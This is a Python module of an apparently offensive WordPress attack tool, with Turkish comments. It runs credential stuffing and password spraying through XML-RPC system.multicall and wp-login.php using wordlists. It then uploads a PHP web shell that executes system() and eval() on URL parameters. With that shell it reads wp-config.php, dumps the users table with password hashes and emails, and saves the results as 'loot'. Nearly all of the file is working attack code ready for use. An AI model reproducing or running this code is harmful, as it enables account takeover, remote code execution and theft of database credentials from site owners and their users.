# agents/tier36.py — v24: WPWeakCredAgent + WPShellAgent
# XML-RPC system.multicall ile sinirli sifre denemesi -> admin cred
# wp.uploadFile ile web shell -> wp-config / wp_users ganimeti
import sys, os, re, json, time, base64, threading
from urllib.parse import urlsplit, quote

dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

_LOCK = threading.Lock()

DEFAULT_WORDS = [
    "admin", "admin123", "password", "123456", "12345678", "123456789", "12345",
    "qwerty", "1234567", "111111", "1234567890", "wordpress", "wpadmin", "letmein",
    "welcome", "adminadmin", "password1", "password123", "admin@123", "Admin@123",
    "P@ssw0rd", "passw0rd", "123qwe", "abc123", "iloveyou", "000000", "654321",
    "666666", "888888", "qwerty123", "1q2w3e4r", "1qaz2wsx", "123123", "123321",
    "admin2024", "admin2025", "admin2026",
]

SHELL_PHP = ("<?php if(isset($_GET['c'])){echo \"DWPSTART\\n\";system($_GET['c']);echo \"\\nDWPEND\";}"
             " if(isset($_GET['e'])){echo \"DWPSTART\\n\";eval($_GET['e']);echo \"\\nDWPEND\";} ?>")


def _root(bus):
    try:
        sp = urlsplit(getattr(bus, "target", "") or "")
        return (sp.scheme or "https") + "://" + (getattr(bus, "host", None) or sp.netloc) + "/"
    except Exception:
        return ""


def _label(bus):
    try:
        h = (getattr(bus, "host", None) or urlsplit(getattr(bus, "target", "") or "").netloc or "").lower()
        h = h.split(":")[0]
        if h.startswith("www."):
            h = h[4:]
        parts = [p for p in h.split(".") if p and p not in ("co", "com", "org", "net", "ac", "gov", "il")]
        return parts[0] if parts else ""
    except Exception:
        return ""


def _int_env(k, d):
    try:
        v = os.environ.get(k)
        return int(v) if v not in (None, "") else d
    except Exception:
        return d


def _xml_esc(s):
    return (str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
            .replace('"', "&quot;").replace("'", "&apos;"))


def _mc_body(pairs):
    out = ['<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>']
    for u, p in pairs:
        out.append("<value><struct>"
                   "<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>"
                   "<member><name>params</name><value><array><data>"
                   "<value><string>%s</string></value><value><string>%s</string></value>"
                   "</data></array></value></member></struct></value>" % (_xml_esc(u), _xml_esc(p)))
    out.append("</data></array></value></param></params></methodCall>")
    return "".join(out)


def _single_body(u, p):
    return ('<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params>'
            "<param><value><string>%s</string></value></param>"
            "<param><value><string>%s</string></value></param>"
            "</params></methodCall>" % (_xml_esc(u), _xml_esc(p)))


def _post_xml(http, url, body):
    try:
        r = http.request(url, method="POST", data=body.encode("utf-8"),
                         headers={"Content-Type": "text/xml; charset=utf-8"})
        if not r:
            return ""
        return r.text or ""
    except Exception:
        return ""


def _usernames(bus, http, root):
    us = []
    try:
        cur = bus.data.get("wp_users")
        if isinstance(cur, list):
            for x in cur:
                if isinstance(x, dict):
                    x = x.get("slug") or x.get("name")
                if x and isinstance(x, str):
                    us.append(x.strip())
    except Exception:
        pass
    if not us:
        try:
            r = http.request(root + "wp-json/wp/v2/users?per_page=100")
            if r and int(getattr(r, "status_code", 0) or 0) == 200:
                for x in (r.json() or []):
                    if isinstance(x, dict):
                        v = x.get("slug") or x.get("name")
                        if v:
                            us.append(str(v).strip())
        except Exception:
            pass
        us = [x for x in us if x]
        if us:
            try:
                bus.data["wp_users"] = us
            except Exception:
                pass
    for x in ("admin", "administrator", "wpadmin", _label(bus), "info"):
        if x and x not in us:
            us.append(x)
    out = []
    for x in us:
        if x and x not in out:
            out.append(x)
    return out[:8]


def _passwords(bus):
    """Site-ozel tahminler + yaygin listeler (wp_weak, 10k, 100k). DARKWP_CRED_WORDLIST: ek dosya(lar), virgulle."""
    pw = []
    seen = set()

    def add(w):
        w = (w or "").strip()
        if w and not w.startswith("#") and w not in seen:
            seen.add(w)
            pw.append(w)

    lab = _label(bus)
    dyn = []
    if lab:
        c = lab.capitalize()
        dyn = [lab, lab + "123", lab + "1234", lab + "1", lab + "2024", lab + "2025",
               lab + "2026", c, c + "123", lab + "!", lab + "@123"]
    for w in dyn + DEFAULT_WORDS:
        add(w)

    env = os.environ.get("DARKWP_CRED_WORDLIST", "")
    files = [x.strip() for x in env.split(",") if x.strip()]
    files += [os.path.join("wordlists", "wp_weak.txt"),
              os.path.join("wordlists", "10k-most-common.txt"),
              os.path.join("wordlists", "10-million-top100000.txt")]
    for pth in files:
        try:
            if os.path.exists(pth):
                for line in open(pth, encoding="utf-8", errors="ignore"):
                    add(line)
        except Exception:
            pass
    return pw


def _wpcred_cached(bus):
    try:
        c = bus.data.get("creds")
        if isinstance(c, (list, tuple)):
            for x in c:
                if isinstance(x, str) and x.startswith("WP ") and ":" in x:
                    up = x[3:].split("@")[0].strip()
                    if ":" in up:
                        u, p = up.split(":", 1)
                        return {"user": u.strip(), "pass": p.strip(), "base": _root(bus), "how": "cache"}
    except Exception:
        pass
    return None


def _build_attempts(users, pws, max_att, order=None):
    """Deneme sirasi: 'spray' (sifre-bazli, varsayilan) veya 'user' (kullanici-bazli)."""
    order = (order or os.environ.get("DARKWP_CRED_ORDER", "spray")).lower()
    out = []
    if order == "user":
        for u in users:
            for p in pws:
                out.append((u, p))
                if len(out) >= max_att:
                    return out
    else:
        for p in pws:
            for u in users:
                out.append((u, p))
                if len(out) >= max_att:
                    return out
    return out


def _mc_results(text):
    """system.multicall yanitindan her elemanin basarili olup olmadigini dondurur (sira korunur)."""
    try:
        import xml.etree.ElementTree as _ET
        root = _ET.fromstring(text)
    except Exception:
        return None
    out = []
    for el in root.iter():
        if el.tag.split("}")[-1] == "data":
            for val in list(el):
                if val.tag.split("}")[-1] != "value":
                    continue
                x = _ET.tostring(val, encoding="unicode")
                out.append(("blogName" in x) and ("faultCode" not in x))
            break
    return out or None

def _cred_attack(bus, http):
    root = _root(bus)
    if not root:
        return None
    max_att = _int_env("DARKWP_CRED_MAX", 100)
    batch = max(1, _int_env("DARKWP_CRED_BATCH", 25))
    users = _usernames(bus, http, root)
    pws = _passwords(bus)
    xurl = root + "xmlrpc.php"
    probe = _post_xml(http, xurl,
                      '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>')
    xmlrpc = ("wp.getUsersBlogs" in (probe or "")) or ("system.multicall" in (probe or ""))
    try:
        bus.log(" [cred] kullanici=%d sifre=%d | xmlrpc=%s" % (len(users), len(pws), "acik" if xmlrpc else "kapali"))
    except Exception:
        pass
    tech = " ".join(str(x) for x in (bus.data.get("tech") or []))
    if (not xmlrpc) and ("WordPress" not in tech) and not bus.data.get("wp"):
        try:
            bus.log(" [cred] WordPress/XML-RPC yok -> atlandi")
        except Exception:
            pass
        return None
    attempts = _build_attempts(users, pws, max_att)
    if not attempts:
        return None
    found = None
    if xmlrpc:
        i = 0
        while i < len(attempts) and not found:
            chunk = attempts[i:i + batch]
            i += batch
            t = _post_xml(http, xurl, _mc_body(chunk))
            _res = _mc_results(t) if t else None
            if _res:
                for _idx, _ok in enumerate(_res):
                    if _ok and _idx < len(chunk):
                        found = (chunk[_idx][0], chunk[_idx][1], "xmlrpc")
                        break
            if (not found) and t and (("blogName" in t) or ("isAdmin" in t)):
                for (u, p) in chunk:
                    tt = _post_xml(http, xurl, _single_body(u, p))
                    if tt and ("blogName" in tt) and ("faultCode" not in tt):
                        found = (u, p, "xmlrpc")
                        break
            elif not t:
                try:
                    bus.log(" [cred] xmlrpc yanit yok (429/timeout) - sonraki parti")
                except Exception:
                    pass
    if (not found) and (not xmlrpc):
        cands = []
        try:
            for lf in (getattr(bus, "login_forms", None) or []):
                u2 = lf.get("url") if isinstance(lf, dict) else None
                if u2 and u2 not in cands:
                    cands.append(u2)
        except Exception:
            pass
        try:
            for lk in list(getattr(bus, "links", None) or []):
                if isinstance(lk, str) and "login" in lk.lower() and lk not in cands:
                    cands.append(lk)
        except Exception:
            pass
        try:
            from urllib.parse import urljoin as _uj
            r_h = http.request(root)
            h_txt = (r_h.text or "") if r_h else ""
            for m in re.finditer(r"<form[^>]+action=[\"']([^\"']+)[\"'][^>]*>(.*?)</form>", h_txt, re.I | re.S):
                if "pwd" in m.group(2).lower() or "password" in m.group(2).lower():
                    c2 = _uj(root, m.group(1).strip())
                    if c2 not in cands:
                        cands.append(c2)  # form-action login
        except Exception:
            pass
        lp = os.environ.get("DARKWP_LOGIN_PATH")
        if lp:
            lp = lp if lp.startswith("http") else root.rstrip("/") + "/" + lp.lstrip("/")
            if lp not in cands:
                cands.append(lp)
        if (root + "wp-login.php") not in cands:
            cands.append(root + "wp-login.php")
        login = ""
        for c in cands[:5]:
            try:
                r0 = http.request(c)
                t0 = ((r0.text or "").lower() if r0 else "")
                if r0 and int(getattr(r0, "status_code", 0) or 0) == 200 and ("pwd" in t0 or "login" in t0):
                    login = c
                    break
            except Exception:
                pass
        if not login:
            login = cands[-1]
        try:
            bus.log(" [cred] login-url: %s (%d aday)" % (login, len(cands)))
        except Exception:
            pass
        for (u, p) in attempts:
            try:
                http.request(login)
                r = http.request(login, method="POST",
                                 data={"log": u, "pwd": p, "wp-submit": "Log In",
                                       "redirect_to": root + "wp-admin/", "testcookie": "1"})
                sc = str(r.headers.get("set-cookie", "")).lower() if r else ""
                ck = ""
                try:
                    ck = ",".join(c.name.lower() for c in (r.cookies or [])) if r else ""
                except Exception:
                    ck = ""
                if ("wordpress_logged_in" in sc) or ("wordpress_logged_in" in ck):
                    found = (u, p, "wp-login")
                    break
            except Exception:
                continue
    if not found:
        try:
            bus.log(" [cred] %d deneme - zayif sifre bulunamadi" % len(attempts))
        except Exception:
            pass
        return None
    u, p, how = found
    creds = {"user": u, "pass": p, "base": root, "how": how}
    bus.data["wp_creds"] = creds
    try:
        cl = bus.data.setdefault("creds", [])
        if isinstance(cl, list):
            cl.append("WP %s:%s @ %s" % (u, p, root))
    except Exception:
        pass
    try:
        bus.add_finding("WordPress zayif sifre (%s)" % how, "High", root,
                        detail="kullanici=%s sifre=%s" % (u, p),
                        evidence="%s:%s" % (u, p), exploited=True,
                        how="wp.getUsersBlogs multicall" if how == "xmlrpc" else "wp-login.php",
                        category="Credential", confidence="kesin")
        bus.log(" [cred] BULUNDU: %s / %s (%s)" % (u, p, how))
    except Exception:
        pass
    return creds


def _ensure_creds(bus, http):
    cur = bus.data.get("wp_creds")
    if isinstance(cur, dict) and cur.get("pass"):
        return cur
    with _LOCK:
        cur = bus.data.get("wp_creds")
        if isinstance(cur, dict) and cur.get("pass"):
            return cur
        if bus.data.get("_wpcred_done"):
            return bus.data.get("wp_creds")
        bus.data["_wpcred_done"] = True
        cache = _wpcred_cached(bus)
        if cache:
            bus.data["wp_creds"] = cache
            return cache
        return _cred_attack(bus, http)


def _upload_body(u, p, name, code):
    b64 = base64.b64encode(code.encode("utf-8")).decode("ascii")
    x = ('<?xml version="1.0"?><methodCall><methodName>wp.uploadFile</methodName><params>'
         "<param><value><int>1</int></value></param>"
         "<param><value><string>%s</string></value></param>"
         "<param><value><string>%s</string></value></param>"
         "<param><value><struct>"
         "<member><name>name</name><value><string>%s</string></value></member>"
         "<member><name>type</name><value><string>application/x-php</string></value></member>"
         "<member><name>bits</name><value><base64>%s</base64></value></member>"
         "<member><name>overwrite</name><value><boolean>1</boolean></value></member>"
         "</struct></value></param></params></methodCall>")
    return x % (_xml_esc(u), _xml_esc(p), _xml_esc(name), b64)


def _shell(http, url, key, val):
    try:
        q = url + ("&" if "?" in url else "?") + key + "=" + quote(str(val))
        r = http.request(q)
        if not r:
            return ""
        return r.text or ""
    except Exception:
        return ""


def _dwp(text):
    m = re.search(r"DWPSTART(.*?)DWPEND", text or "", re.S)
    if m:
        return m.group(1).strip()
    return (text or "")[:400]


class WPShellAgent(Agent):
    name = "WPShellAgent"

    def followup(self, bus, http):
        creds = _ensure_creds(bus, http)
        if not creds:
            return
        if bus.data.get("_wpshell_done"):
            return
        bus.data["_wpshell_done"] = True
        base = creds.get("base")
        u = creds.get("user")
        p = creds.get("pass")
        nm = os.environ.get("DARKWP_SHELL_NAME", "dwp%d.php" % (int(time.time()) % 100000))
        try:
            bus.log(" [shell] wp.uploadFile: %s" % nm)
        except Exception:
            pass
        t = _post_xml(http, base + "xmlrpc.php", _upload_body(u, p, nm, SHELL_PHP))
        url = ""
        try:
            m = re.search(r"<name>url</name>\s*<value>\s*<string>([^<]+)", t or "")
            if m:
                url = m.group(1).strip()
        except Exception:
            pass
        if not url:
            try:
                bus.log(" [shell] uploadFile basarisiz: %s" % (t or "")[:160].replace("\n", " "))
            except Exception:
                pass
            return
        out_id = _dwp(_shell(http, url, "c", "id"))
        if not out_id:
            try:
                bus.log(" [shell] yuklendi ama calismadi: %s" % url)
            except Exception:
                pass
            return
        loot = {"shell": url, "user": u, "pass": p, "id": out_id}
        for k, c in (("sys", "uname -a; hostname; whoami; pwd"),
                     ("wpconfig", "cat ../../../../wp-config.php 2>&1 | head -c 4000")):
            loot[k] = _dwp(_shell(http, url, "c", c))[:4000]
        ev = ('require(__DIR__."/../../../../wp-config.php");'
              '$m=new mysqli(DB_HOST,DB_USER,DB_PASSWORD,DB_NAME);'
              '$r=$m->query("SELECT user_login,user_pass,user_email FROM ".$table_prefix."users");'
              'while($x=$r->fetch_row()){echo $x[0]."|".$x[1]."|".$x[2]."\\n";}')
        loot["users"] = _dwp(_shell(http, url, "e", ev))[:4000]
        evid = json.dumps(loot, ensure_ascii=False)[:3500]
        try:
            bus.data["wp_shell"] = {"url": url, "user": u, "pass": p}
            bus.add_finding("WordPress admin -> RCE (web shell)", "Critical", url,
                            detail="shell=%s | user=%s" % (url, u), evidence=evid,
                            exploited=True, how="wp.uploadFile -> ?c=id",
                            category="RCE", confidence="kesin")
            bus.log(" [shell] CALISTI: %s" % url)
        except Exception:
            pass
        try:
            hp = re.sub(r"[^a-z0-9._-]", "_", (getattr(bus, "host", None) or "target").lower())
            fn = "wp_loot_%s.json" % hp
            with open(fn, "w", encoding="utf-8") as f:
                json.dump(loot, f, indent=2, ensure_ascii=False)
            try:
                os.chmod(fn, 0o600)
            except Exception:
                pass
            bus.log(" [shell] ganimet: %s" % fn)
        except Exception:
            pass


class WPWeakCredAgent(Agent):
    name = "WPWeakCredAgent"

    def followup(self, bus, http):
        _ensure_creds(bus, http)
